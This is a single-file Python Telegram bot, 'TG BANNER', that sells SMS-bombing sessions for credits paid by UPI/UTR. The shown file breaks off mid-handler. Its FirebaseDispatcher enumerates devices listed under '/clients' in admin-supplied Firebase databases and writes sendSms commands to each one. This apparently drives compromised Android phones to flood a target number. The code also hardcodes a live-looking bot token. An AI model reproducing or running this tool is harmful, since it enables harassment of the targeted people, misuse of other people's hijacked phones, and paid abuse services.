# main.py — TG BANNER (Single-File, SQLite + Firebase Auto-Scan + Force Join + UTR Auto-Verify)
# pip install python-telegram-bot requests aiohttp
# Run: python main.py

import os
import io
import csv
import json
import time
import random
import string
import sqlite3
import asyncio
import logging
import threading
from datetime import datetime, timedelta
from http.server import HTTPServer, BaseHTTPRequestHandler

import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.error import BadRequest, Forbidden, NetworkError, TelegramError, TimedOut
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    filters, ContextTypes, ApplicationHandlerStop
)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s — %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("banner")

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "8792016452:AAEw0Q8XGeeLjQqiVndEV6xr8Pzkg7ccFsk")
OWNER_ID = 8723095427
OWNER_USERNAME = "@cyberrax"
DB_PATH = "bannerbot.db"
BOT_NAME = "TG BANNER"
PORT = int(os.getenv("PORT", "10000"))

WELCOME_CREDITS = 10
REFERRAL_CREDITS = 10
UTP_API_URL = "https://autopay-anuragxanu-nothing.vercel.app/api/verify"

FIREBASE_SCAN_INTERVAL = 5 * 24 * 60 * 60   # 5 days
FIREBASE_HEALTH_TIMEOUT = 8

# ============================================================
# HEALTH SERVER (Render port binding)
# ============================================================
class _HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"TG BANNER running")
    def log_message(self, *args):
        pass

def _start_health_server():
    try:
        srv = HTTPServer(("0.0.0.0", PORT), _HealthHandler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        log.info(f"[health] 0.0.0.0:{PORT}")
    except Exception as e:
        log.warning(f"[health] failed: {e}")

# ============================================================
# SQLITE DATABASE
# ============================================================
def db():
    conn = sqlite3.connect(DB_PATH, timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn

def db_init():
    conn = db()
    c = conn.cursor()
    c.executescript("""
    CREATE TABLE IF NOT EXISTS users (
        user_id INTEGER PRIMARY KEY,
        first_name TEXT,
        last_name TEXT,
        username TEXT,
        is_blocked INTEGER DEFAULT 0,
        is_admin INTEGER DEFAULT 0,
        joined_at TEXT,
        credits INTEGER DEFAULT 0,
        total_sessions INTEGER DEFAULT 0,
        total_sms INTEGER DEFAULT 0,
        total_spent_inr INTEGER DEFAULT 0,
        referred_by INTEGER,
        captcha_passed INTEGER DEFAULT 0
    );
    CREATE TABLE IF NOT EXISTS sessions (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        target_number TEXT,
        custom_message TEXT,
        requested INTEGER,
        delivered INTEGER DEFAULT 0,
        refunded_credits INTEGER DEFAULT 0,
        status TEXT DEFAULT 'RUNNING',
        started_at TEXT,
        ended_at TEXT
    );
    CREATE TABLE IF NOT EXISTS payments (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        username TEXT,
        first_name TEXT,
        amount_inr INTEGER,
        utr_number TEXT UNIQUE,
        screenshot_file_id TEXT,
        credits_awarded INTEGER,
        status TEXT DEFAULT 'PENDING',
        created_at TEXT,
        confirmed_at TEXT
    );
    CREATE TABLE IF NOT EXISTS groups (
        group_id INTEGER PRIMARY KEY,
        title TEXT,
        approved INTEGER DEFAULT 0
    );
    CREATE TABLE IF NOT EXISTS referrals (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        referrer_id INTEGER,
        referred_id INTEGER,
        rewarded INTEGER DEFAULT 1,
        created_at TEXT
    );
    CREATE TABLE IF NOT EXISTS plans (
        pid INTEGER PRIMARY KEY AUTOINCREMENT,
        name TEXT,
        qr_url TEXT,
        price_inr INTEGER,
        credits INTEGER,
        active INTEGER DEFAULT 1,
        created_at TEXT
    );
    CREATE TABLE IF NOT EXISTS used_utrs (
        utr TEXT PRIMARY KEY,
        uid TEXT,
        amount INTEGER,
        used_at TEXT
    );
    CREATE TABLE IF NOT EXISTS settings (
        key TEXT PRIMARY KEY,
        value TEXT
    );
    CREATE TABLE IF NOT EXISTS firebase_urls (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        url TEXT UNIQUE,
        status TEXT DEFAULT 'unknown',
        online_devices INTEGER DEFAULT 0,
        offline_devices INTEGER DEFAULT 0,
        total_devices INTEGER DEFAULT 0,
        last_checked TEXT,
        added_at TEXT,
        added_by INTEGER,
        fail_count INTEGER DEFAULT 0
    );
    CREATE TABLE IF NOT EXISTS force_channels (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        channel_id TEXT UNIQUE,
        channel_link TEXT,
        title TEXT,
        active INTEGER DEFAULT 1,
        added_at TEXT,
        added_by INTEGER
    );
    """)
    conn.commit()
    conn.close()

db_init()

def _now():
    return datetime.utcnow().isoformat()

def set_defaults():
    conn = db()
    c = conn.cursor()
    c.execute("INSERT OR IGNORE INTO users (user_id, first_name, is_admin, joined_at, captcha_passed, credits) VALUES (?,?,?,?,?,?)",
              (OWNER_ID, "Owner", 1, _now(), 1, 9999))
    c.execute("INSERT OR IGNORE INTO settings (key,value) VALUES ('upi_id','')")
    conn.commit()
    conn.close()

set_defaults()

# ============================================================
# DB HELPERS
# ============================================================
def get_user(uid):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT * FROM users WHERE user_id=?", (int(uid),))
    r = c.fetchone()
    conn.close()
    return dict(r) if r else None

def upsert_user(tg_user, referred_by=None):
    uid = tg_user.id
    conn = db()
    c = conn.cursor()
    c.execute("SELECT 1 FROM users WHERE user_id=?", (uid,))
    if not c.fetchone():
        c.execute("""INSERT INTO users (user_id, first_name, last_name, username, joined_at, credits, referred_by, captcha_passed)
                     VALUES (?,?,?,?,?,?,?,?)""",
                  (uid, tg_user.first_name, tg_user.last_name, tg_user.username,
                   _now(), WELCOME_CREDITS, referred_by, 1 if uid == OWNER_ID else 0))
        conn.commit()
        conn.close()
        if referred_by and referred_by != uid:
            _record_referral(referred_by, uid)
            return referred_by
        return None
    conn.close()
    return None

def _record_referral(referrer_id, referred_id):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT 1 FROM referrals WHERE referred_id=?", (referred_id,))
    if c.fetchone():
        conn.close()
        return
    c.execute("INSERT INTO referrals (referrer_id, referred_id, rewarded, created_at) VALUES (?,?,1,?)",
              (referrer_id, referred_id, _now()))
    c.execute("UPDATE users SET credits = credits + ? WHERE user_id=?", (REFERRAL_CREDITS, referrer_id))
    conn.commit()
    conn.close()

def add_credits(uid, amount):
    conn = db()
    c = conn.cursor()
    c.execute("UPDATE users SET credits = MAX(0, credits + ?) WHERE user_id=?", (amount, uid))
    conn.commit()
    r = c.execute("SELECT credits FROM users WHERE user_id=?", (uid,)).fetchone()
    conn.close()
    return r["credits"] if r else 0

def is_admin(uid):
    if uid == OWNER_ID:
        return True
    u = get_user(uid)
    return bool(u and u.get("is_admin"))

def is_blocked(uid):
    u = get_user(uid)
    return bool(u and u.get("is_blocked"))

def get_setting(key, default=""):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT value FROM settings WHERE key=?", (key,))
    r = c.fetchone()
    conn.close()
    return r["value"] if r else default

def set_setting(key, value):
    conn = db()
    c = conn.cursor()
    c.execute("INSERT INTO settings (key,value) VALUES (?,?) ON CONFLICT(key) DO UPDATE SET value=?",
              (key, value, value))
    conn.commit()
    conn.close()

def load_plans(active_only=True):
    conn = db()
    c = conn.cursor()
    q = "SELECT * FROM plans" + (" WHERE active=1" if active_only else "") + " ORDER BY price_inr ASC"
    c.execute(q)
    rows = [dict(r) for r in c.fetchall()]
    conn.close()
    return rows

def get_plan(pid):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT * FROM plans WHERE pid=?", (pid,))
    r = c.fetchone()
    conn.close()
    return dict(r) if r else None

def create_session(user_id, target, message, requested):
    conn = db()
    c = conn.cursor()
    c.execute("""INSERT INTO sessions (user_id, target_number, custom_message, requested, status, started_at)
                 VALUES (?,?,?,?,'RUNNING',?)""",
              (user_id, target, message, requested, _now()))
    sid = c.lastrowid
    c.execute("UPDATE users SET credits = MAX(0, credits - ?), total_sessions = total_sessions + 1 WHERE user_id=?",
              (requested, user_id))
    conn.commit()
    conn.close()
    return sid

def finalize_session(session_id, delivered):
    conn = db()
    c = conn.cursor()
    c.execute("SELECT user_id, requested FROM sessions WHERE id=?", (session_id,))
    s = c.fetchone()
    if not s:
        conn.close()
        return
    requested = s["requested"]
    refunded = max(0, requested - delivered)
    c.execute("UPDATE sessions SET delivered=?, refunded_credits=?, status='COMPLETED', ended_at=? WHERE id=?",
              (delivered, refunded, _now(), session_id))
    if refunded > 0:
        c.execute("UPDATE users SET credits = credits + ? WHERE user_id=?", (refunded, s["user_id"]))
    c.execute("UPDATE users SET total_sms = total_sms + ? WHERE user_id=?", (delivered, s["user_id"]))
    conn.commit()
    conn.close()

# ============================================================
# FIREBASE MANAGEMENT
# ============================================================
def normalize_fb_url(url):
    if not url:
        return ""
    url = url.strip().rstrip("/")
    for s in ["/clients.json", "/clients", "/.json", "/webhookEvent"]:
        if url.endswith(s):
            url = url[:-len(s)]
    if url.startswith("http://"):
        url = "https://" + url[7:]
    elif not url.startswith("https://"):
        url = "https://" + url
    return url.rstrip("/")

def add_firebase_url(url, added_by):
    url = normalize_fb_url(url)
    if not url:
        return False
    conn = db()
    c = conn.cursor()
    c.execute("INSERT OR IGNORE INTO firebase_urls (url, status, last_checked, added_at, added_by) VALUES (?,?,?,?,?)",
              (url, "unknown", _now(), _now(), added_by))
    conn.commit()
    conn.close()
    return True

def remove_firebase_url(url):
    conn = db()
    c = conn.cursor()
    c.execute("DELETE FROM firebase_urls WHERE url=?", (url,))
    conn.commit()
    conn.close()

def get_all_firebase_urls():
    conn = db()
    c = conn.cursor()
    c.execute("SELECT * FROM firebase_urls ORDER BY id")
    rows = [dict(r) for r in c.fetchall()]
    conn.close()
    return rows

def scan_firebase_url(url):
    """Returns (status, online, offline, total)"""
    try:
        r = requests.get(url.rstrip("/") + "/clients.json?shallow=true", timeout=FIREBASE_HEALTH_TIMEOUT)
        if r.status_code != 200:
            return "dead", 0, 0, 0
        data = r.json()
        if not isinstance(data, dict):
            return "empty", 0, 0, 0
        total = len(data.keys())
        online = offline = 0
        for dev_id in list(data.keys())[:20]:
            try:
                r2 = requests.get(url.rstrip("/") + f"/clients/{dev_id}.json", timeout=FIREBASE_HEALTH_TIMEOUT)
                if r2.status_code == 200:
                    dd = r2.json()
                    if isinstance(dd, dict):
                        if dd.get("isOnline") or dd.get("online") or dd.get("connected"):
                            online += 1
                        else:
                            offline += 1
            except Exception:
                pass
        if online > 0:
            return "live", online, offline, total
        elif offline > 0:
            return "offline", online, offline, total
        return "empty", 0, 0, total
    except Exception:
        return "dead", 0, 0, 0

def update_firebase_scan_result(url, status, online, offline, total):
    conn = db()
    c = conn.cursor()
    c.execute("""UPDATE firebase_urls SET status=?, online_devices=?, offline_devices=?, total_devices=?, last_checked=?
                 WHERE url=?""",
              (status, online, offline, total, _now(), url))
    if status == "dead":
        c.execute("UPDATE firebase_urls SET fail_count = fail_count + 1 WHERE url=?", (url,))
    else:
        c.execute("UPDATE firebase_urls SET fail_count = 0 WHERE url=?", (url,))
    conn.commit()
    conn.close()

def delete_dead_firebase_urls():
    """Delete URLs that failed 2 consecutive scans"""
    conn = db()
    c = conn.cursor()
    c.execute("SELECT url, fail_count FROM firebase_urls WHERE fail_count >= 2")
    rows = c.fetchall()
    deleted = []
    for r in rows:
        c.execute("DELETE FROM firebase_urls WHERE url=?", (r["url"],))
        deleted.append(r["url"])
    conn.commit()
    conn.close()
    return deleted

async def firebase_scan_worker(app):
    """Scan all firebase URLs, delete dead ones"""
    while True:
        try:
            urls = get_all_firebase_urls()
            if not urls:
                await asyncio.sleep(60)
                continue
            log.info(f"[fb-scan] scanning {len(urls)} URLs")
            loop = asyncio.get_event_loop()
            for row in urls:
                url = row["url"]
                try:
                    status, online, offline, total = await loop.run_in_executor(None, scan_firebase_url, url)
                    update_firebase_scan_result(url, status, online, offline, total)
                except Exception as e:
                    log.warning(f"[fb-scan] {url}: {e}")
            deleted = delete_dead_firebase_urls()
            if deleted:
                log.info(f"[fb-scan] auto-removed {len(deleted)} dead URLs")
                try:
                    await app.bot.send_message(
                        OWNER_ID,
                        f"🧹 <b>Auto-removed {len(deleted)} dead Firebase URLs</b>",
                        parse_mode="HTML")
                except Exception:
                    pass
            log.info(f"[fb-scan] done")
        except Exception as e:
            log.error(f"[fb-scan] worker error: {e}")
        await asyncio.sleep(FIREBASE_SCAN_INTERVAL)

def get_online_firebase_urls():
    conn = db()
    c = conn.cursor()
    c.execute("SELECT url FROM firebase_urls WHERE status='live' OR status='offline'")
    rows = [r["url"] for r in c.fetchall()]
    conn.close()
    return rows

# ============================================================
# FIREBASE DISPATCHER
# ============================================================
class FirebaseDispatcher:
    async def scan(self):
        urls = get_online_firebase_urls()
        return {"urls": len(urls)}

    async def deliver(self, target, message, requested, on_progress=None):
        urls = get_online_firebase_urls()
        if not urls:
            return 0
        delivered = 0
        loop = asyncio.get_event_loop()
        for url in urls:
            if delivered >= requested:
                break
            try:
                r = await loop.run_in_executor(
                    None,
                    lambda u=url: requests.get(u + "/clients.json?shallow=true", timeout=8)
                )
                if r.status_code != 200:
                    continue
                data = r.json()
                if not isinstance(data, dict):
                    continue
                for dev_id in list(data.keys())[:10]:
                    if delivered >= requested:
                        break
                    try:
                        url2 = url.rstrip("/") + f"/clients/{dev_id}/webhookEvent/sendSms.json"
                        payload = {
                            "from": 0, "to": str(target), "message": message,
                            "simSlot": 0, "isSended": False,
                            "timestamp": int(time.time() * 1000)
                        }
                        await loop.run_in_executor(
                            None,
                            lambda u=url2, p=payload: requests.put(u, json=p, timeout=8)
                        )
                        delivered += 1
                        if on_progress:
                            await on_progress(delivered, requested)
                    except Exception:
                        pass
            except Exception:
                pass
        return delivered

firebase_dispatcher = FirebaseDispatcher()

# ============================================================
# UTR AUTO-VERIFY
# ============================================================
def verify_utr_api(utr, amount):
    try:
        r = requests.get(UTP_API_URL, params={"utr": utr, "amount": amount}, timeout=20)
        return r.json()
    except Exception as e:
        return {"status": "error", "message": f"API error: {str(e)[:60]}", "utr": utr}

# ============================================================
# FORCE JOIN
# ============================================================
def get_force_channels():
    conn = db()
    c = conn.cursor()
    c.execute("SELECT * FROM force_channels WHERE active=1 ORDER BY id")
    rows = [dict(r) for r in c.fetchall()]
    conn.close()
    return rows

def add_force_channel(channel_id, channel_link, title, added_by):
    conn = db()
    c = conn.cursor()
    c.execute("INSERT OR REPLACE INTO force_channels (channel_id, channel_link, title, active, added_at, added_by) VALUES (?,?,?,1,?,?)",
              (channel_id, channel_link, title, _now(), added_by))
    conn.commit()
    conn.close()

def remove_force_channel(channel_id):
    conn = db()
    c = conn.cursor()
    c.execute("DELETE FROM force_channels WHERE channel_id=?", (channel_id,))
    conn.commit()
    conn.close()

async def check_force_join(ctx, uid):
    channels = get_force_channels()
    if not channels:
        return True
    if uid == OWNER_ID:
        return True
    missing = []
    for ch in channels:
        try:
            member = await ctx.bot.get_chat_member(int(ch["channel_id"]), uid)
            if member.status not in ("member", "administrator", "creator"):
                missing.append(ch)
        except Exception:
            missing.append(ch)
    return len(missing) == 0, missing

def force_join_kb(missing):
    kb = []
    for ch in missing:
        kb.append([InlineKeyboardButton(f"📢 Join {ch.get('title') or ch['channel_id']}", url=ch["channel_link"])])
    kb.append([InlineKeyboardButton("✅ I Joined", callback_data="check_join")])
    return InlineKeyboardMarkup(kb)

# ============================================================
# KEYBOARDS
# ============================================================
def B(t, d):
    return InlineKeyboardButton(t, callback_data=d)

def main_menu(uid):
    kb = [
        [B("💣 SMS Bombing", "nav_bomb"), B("📜 My History", "nav_history")],
        [B("💳 Add Credit", "nav_credit"), B("👤 My Profile", "nav_profile")],
        [B("🔗 Referral", "nav_referral"), B("📖 Guide", "nav_guide")],
        [B("💳 My Payments", "nav_mypayments"), B("❓ Help", "nav_help")],
    ]
    if is_admin(uid):
        kb.insert(0, [B("🛠️ ADMIN PANEL", "nav_admin")])
    return InlineKeyboardMarkup(kb)

def admin_kb():
    return InlineKeyboardMarkup([
        [B("📊 System Stats", "adm_stats"), B("👥 Users", "adm_users")],
        [B("💰 Give Credits", "adm_give"), B("💳 Deduct Credits", "adm_deduct")],
        [B("📦 Plans", "adm_plans"), B("➕ Add Plan", "adm_add_plan")],
        [B("💳 Pending Payments", "adm_payments"), B("📢 Broadcast", "adm_broadcast")],
        [B("🔥 Firebase URLs", "adm_firebase"), B("➕ Add Firebase URL", "adm_add_fb")],
        [B("📤 Bulk Add Firebase", "adm_bulk_fb"), B("🧹 Remove Dead", "adm_clean_fb")],
        [B("🔗 Force Join", "adm_forcejoin"), B("➕ Add Force Join", "adm_add_fj")],
        [B("🚫 Ban User", "adm_ban"), B("✅ Unban User", "adm_unban")],
        [B("⚙️ Set UPI ID", "adm_upi"), B("💾 Export", "adm_export")],
        [B("⬅️ Back", "nav_main")],
    ])

def plans_menu():
    plans = load_plans(True)
    kb = [[B(f"💳 {p['name']} — ₹{p['price_inr']} ({p['credits']}c)", f"plan_{p['pid']}")] for p in plans]
    kb.append([B("⬅️ Back", "nav_main")])
    return InlineKeyboardMarkup(kb)

def plan_buy_menu(pid):
    return InlineKeyboardMarkup([
        [B("✅ I Have Paid — Send UTR", f"pay_utr_{pid}")],
        [B("⬅️ Back", "nav_credit")],
    ])

def cancel_menu():
    return InlineKeyboardMarkup([[B("❌ Cancel", "nav_main")]])

# ============================================================
# HANDLERS
# ============================================================
pending = {}
BOT_APP = None
_bg_tasks = []

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    upsert_user(update.effective_user)
    uid = update.effective_user.id
    if is_blocked(uid):
        await update.message.reply_text("🚫 You are blocked.")
        return
    # Force join check
    res = await check_force_join(ctx, uid)
    if res is not True:
        ok, missing = res
        if not ok:
            await update.message.reply_text(
                "🔒 <b>Channel join required</b>\n\nSab channels join karo, phir 'I Joined' dabao.",
                parse_mode="HTML",
                reply_markup=force_join_kb(missing))
            return
    u = get_user(uid)
    caption = (
        f"💀 <b>{BOT_NAME}</b>\n\n"
        f"👤 <b>{u.get('first_name','User')}</b> (@{u.get('username','—')})\n"
        f"🆔 <code>{uid}</code>\n"
        f"💰 Credits: <b>{u.get('credits',0)}</b>\n"
        f"📩 Total SMS: <b>{u.get('total_sms',0)}</b>\n"
        f"👑 Owner: {OWNER_USERNAME}"
    )
    await update.message.reply_text(caption, parse_mode="HTML", reply_markup=main_menu(uid))

async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("🚫 Admin only.")
        return
    await update.message.reply_text("🛠️ <b>ADMIN CONTROL CENTER</b>", parse_mode="HTML", reply_markup=admin_kb())

async def on_button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    data = q.data
    uid = q.from_user.id
    if is_blocked(uid):
        await q.edit_message_text("🚫 Blocked.")
        return

    if data == "check_join":
        res = await check_force_join(ctx, uid)
        if res is True:
            await q.edit_message_text("✅ Joined. /start dabao.")
        else:
            ok, missing = res
            if not ok:
                await q.edit_message_text(
                    "❌ Abhi bhi join nahi kiya:\n" + "\n".join(f"• {m['title'] or m['channel_id']}" for m in missing),
                    parse_mode="HTML",
                    reply_markup=force_join_kb(missing))
            else:
                await q.edit_message_text("✅ Joined. /start dabao.")
        return

    if data == "nav_main":
        u = get_user(uid)
        await q.edit_message_text(
            f"💀 <b>{BOT_NAME}</b>\n\n💰 Credits: <b>{u.get('credits',0)}</b>",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_help":
        await q.edit_message_text(
            "❓ <b>Help</b>\n\n• SMS Bombing\n• Add Credit — UTR auto-verify\n• Referral",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_guide":
        await q.edit_message_text(
            "📖 <b>User Guide</b>\n\n1. Buy credits via UTR\n2. Start bombing\n3. Credits deduct automatically",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_profile":
        u = get_user(uid)
        await q.edit_message_text(
            f"👤 <b>Profile</b>\n\n🆔 <code>{uid}</code>\n👤 @{u.get('username','—')}\n"
            f"💰 Credits: <b>{u.get('credits',0)}</b>\n📩 Total SMS: {u.get('total_sms',0)}\n"
            f"💵 Total spent: ₹{u.get('total_spent_inr',0)}",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_referral":
        link = f"https://t.me/{ctx.bot.username}?start=ref_{uid}"
        await q.edit_message_text(
            f"🔗 <b>Referral</b>\n\n<code>{link}</code>\n\n+{REFERRAL_CREDITS} credits per referral",
            parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_history":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT target_number, requested, delivered, status, started_at FROM sessions WHERE user_id=? ORDER BY id DESC LIMIT 10", (uid,))
        rows = c.fetchall()
        conn.close()
        if not rows:
            await q.edit_message_text("📜 No history yet.", reply_markup=main_menu(uid))
            return
        text = "📜 <b>History</b>\n\n"
        for r in rows:
            text += f"• {r['target_number']} — {r['delivered']}/{r['requested']} — {r['status']}\n"
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_mypayments":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT amount_inr, utr_number, status, created_at FROM payments WHERE user_id=? ORDER BY id DESC LIMIT 10", (uid,))
        rows = c.fetchall()
        conn.close()
        if not rows:
            await q.edit_message_text("💳 No payments.", reply_markup=main_menu(uid))
            return
        text = "💳 <b>My Payments</b>\n\n"
        for r in rows:
            text += f"• ₹{r['amount_inr']} — {r['utr_number']} — {r['status']}\n"
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=main_menu(uid))
        return

    if data == "nav_credit":
        plans = load_plans(True)
        if not plans:
            await q.edit_message_text("💳 No plans. Contact admin.", reply_markup=main_menu(uid))
            return
        await q.edit_message_text("💳 <b>Buy Credits</b>\n\nSelect a plan:", parse_mode="HTML", reply_markup=plans_menu())
        return

    if data.startswith("plan_"):
        pid = int(data.split("_")[1])
        p = get_plan(pid)
        if not p:
            await q.edit_message_text("❌ Plan not found.", reply_markup=main_menu(uid))
            return
        text = f"💳 <b>{p['name']}</b>\n\n💰 ₹{p['price_inr']}\n🎁 {p['credits']} credits\n\n"
        if p.get("qr_url"):
            text += f"📸 <a href='{p['qr_url']}'>View QR</a>\n\n"
        text += "Payment ke baad UTR bhejo."
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=plan_buy_menu(pid))
        return

    if data.startswith("pay_utr_"):
        pid = int(data.split("_")[2])
        pending[uid] = {"step": "utr", "plan_id": pid}
        await q.edit_message_text("📝 <b>Send UTR</b>\n\nUTR/Reference number:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "nav_bomb":
        u = get_user(uid)
        if u.get("credits", 0) <= 0:
            await q.edit_message_text("❌ <b>No credits!</b>", parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup([[B("💳 Add Credit", "nav_credit")], [B("⬅️ Back", "nav_main")]]))
            return
        pending[uid] = {"step": "bomb_target"}
        await q.edit_message_text("💣 <b>SMS Bombing — Step 1/3</b>\n\nTarget number (10 digits):", parse_mode="HTML", reply_markup=cancel_menu())
        return

    # ---------- ADMIN ----------
    if data == "nav_admin":
        if not is_admin(uid):
            await q.edit_message_text("🚫 Admin only.", reply_markup=main_menu(uid))
            return
        await q.edit_message_text("🛠️ <b>ADMIN CONTROL CENTER</b>", parse_mode="HTML", reply_markup=admin_kb())
        return

    if data == "adm_stats":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT COUNT(*) FROM users"); uc = c.fetchone()[0]
        c.execute("SELECT COUNT(*) FROM payments WHERE status='CONFIRMED'"); pc = c.fetchone()[0]
        c.execute("SELECT COALESCE(SUM(amount_inr),0) FROM payments WHERE status='CONFIRMED'"); rev = c.fetchone()[0]
        c.execute("SELECT COUNT(*) FROM sessions"); sc = c.fetchone()[0]
        c.execute("SELECT COUNT(*) FROM firebase_urls"); fbc = c.fetchone()[0]
        c.execute("SELECT COUNT(*) FROM firebase_urls WHERE status='live'"); fbl = c.fetchone()[0]
        conn.close()
        await q.edit_message_text(
            f"📊 <b>Statistics</b>\n\n👥 Users: {uc}\n💣 Sessions: {sc}\n💳 Payments: {pc}\n💵 Revenue: ₹{rev}\n"
            f"🔥 Firebase: {fbl}/{fbc} live",
            parse_mode="HTML", reply_markup=admin_kb())
        return

    if data == "adm_users":
        conn = db()
        c = conn.cursor()
        c.execute("SELECT * FROM users ORDER BY user_id DESC LIMIT 30")
        rows = c.fetchall()
        conn.close()
        text = "👥 <b>Users</b>\n\n"
        for u in rows:
            text += f"• <code>{u['user_id']}</code> @{u.get('username','—')} — 💰 {u['credits']}\n"
        await q.edit_message_text(text[:4000], parse_mode="HTML", reply_markup=admin_kb())
        return

    if data == "adm_give":
        pending[uid] = {"step": "adm_give"}
        await q.edit_message_text("💰 <b>Give Credits</b>\n\nFormat: <code>user_id | amount</code>", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_deduct":
        pending[uid] = {"step": "adm_deduct"}
        await q.edit_message_text("💳 <b>Deduct Credits</b>\n\nFormat: <code>user_id | amount</code>", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_plans":
        plans = load_plans(False)
        if not plans:
            await q.edit_message_text("📦 No plans.", reply_markup=admin_kb())
            return
        text = "📦 <b>Plans</b>\n\n"
        for p in plans:
            text += f"• #{p['pid']} {p['name']} — ₹{p['price_inr']} · {p['credits']}c\n"
        kb = [[B(f"🗑 Remove {p['name']}", f"adm_del_plan_{p['pid']}")] for p in plans]
        kb.append([B("⬅️ Back", "nav_admin")])
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(kb))
        return

    if data == "adm_add_plan":
        pending[uid] = {"step": "plan_name"}
        await q.edit_message_text("➕ <b>Add Plan — Step 1/4</b>\n\nPlan name:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data.startswith("adm_del_plan_"):
        pid = int(data.split("_")[3])
        conn = db(); c = conn.cursor()
        c.execute("UPDATE plans SET active=0 WHERE pid=?", (pid,))
        conn.commit(); conn.close()
        await q.edit_message_text(f"✅ Plan #{pid} removed.", reply_markup=admin_kb())
        return

    if data == "adm_payments":
        conn = db(); c = conn.cursor()
        c.execute("SELECT * FROM payments ORDER BY id DESC LIMIT 20")
        rows = c.fetchall(); conn.close()
        if not rows:
            await q.edit_message_text("💳 No payments.", reply_markup=admin_kb())
            return
        text = "💳 <b>Payments</b>\n\n"
        for p in rows:
            text += f"• #{p['id']} — {p['utr_number']} — ₹{p['amount_inr']} — <b>{p['status']}</b>\n"
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=admin_kb())
        return

    # ---------- FIREBASE MGMT ----------
    if data == "adm_firebase":
        urls = get_all_firebase_urls()
        if not urls:
            await q.edit_message_text("🔥 No Firebase URLs. Add one.", reply_markup=admin_kb())
            return
        text = f"🔥 <b>Firebase URLs ({len(urls)})</b>\n\n"
        for u in urls[:20]:
            icon = "✅" if u["status"] == "live" else "⚠️" if u["status"] == "offline" else "❌"
            text += f"{icon} <code>{u['url'][:40]}</code> — {u['online_devices']}/{u['total_devices']}\n"
        kb = [[B(f"🗑 Remove", f"adm_del_fb_{u['id']}")] for u in urls[:10]]
        kb.append([B("⬅️ Back", "nav_admin")])
        await q.edit_message_text(text[:4000], parse_mode="HTML", reply_markup=InlineKeyboardMarkup(kb))
        return

    if data == "adm_add_fb":
        pending[uid] = {"step": "fb_url"}
        await q.edit_message_text("🔥 <b>Add Firebase URL</b>\n\nURL bhejo:", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_bulk_fb":
        pending[uid] = {"step": "fb_bulk"}
        await q.edit_message_text(
            "📤 <b>Bulk Add Firebase URLs</b>\n\nHar line pe ek URL bhejo:",
            parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data == "adm_clean_fb":
        deleted = delete_dead_firebase_urls()
        if deleted:
            await q.edit_message_text(f"🧹 Removed {len(deleted)} dead URLs.", reply_markup=admin_kb())
        else:
            await q.edit_message_text("✅ No dead URLs to remove.", reply_markup=admin_kb())
        return

    if data.startswith("adm_del_fb_"):
        fid = int(data.split("_")[3])
        conn = db(); c = conn.cursor()
        c.execute("DELETE FROM firebase_urls WHERE id=?", (fid,))
        conn.commit(); conn.close()
        await q.edit_message_text("✅ Removed.", reply_markup=admin_kb())
        return

    # ---------- FORCE JOIN MGMT ----------
    if data == "adm_forcejoin":
        chans = get_force_channels()
        if not chans:
            await q.edit_message_text("🔗 No force-join channels.", reply_markup=admin_kb())
            return
        text = f"🔗 <b>Force Join Channels ({len(chans)})</b>\n\n"
        for ch in chans:
            text += f"• {ch['title'] or ch['channel_id']} — {ch['channel_link']}\n"
        kb = [[B(f"🗑 Remove {ch['channel_id']}", f"adm_del_fj_{ch['channel_id']}")] for ch in chans]
        kb.append([B("⬅️ Back", "nav_admin")])
        await q.edit_message_text(text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(kb))
        return

    if data == "adm_add_fj":
        pending[uid] = {"step": "fj_channel_id"}
        await q.edit_message_text("🔗 <b>Add Force Join — Step 1/3</b>\n\nChannel ID (e.g. -1001234567890):", parse_mode="HTML", reply_markup=cancel_menu())
        return

    if data.startswith("adm_del_fj_"):
        cid = data.split("_", 3)[3]
        remove_force_channel(cid)
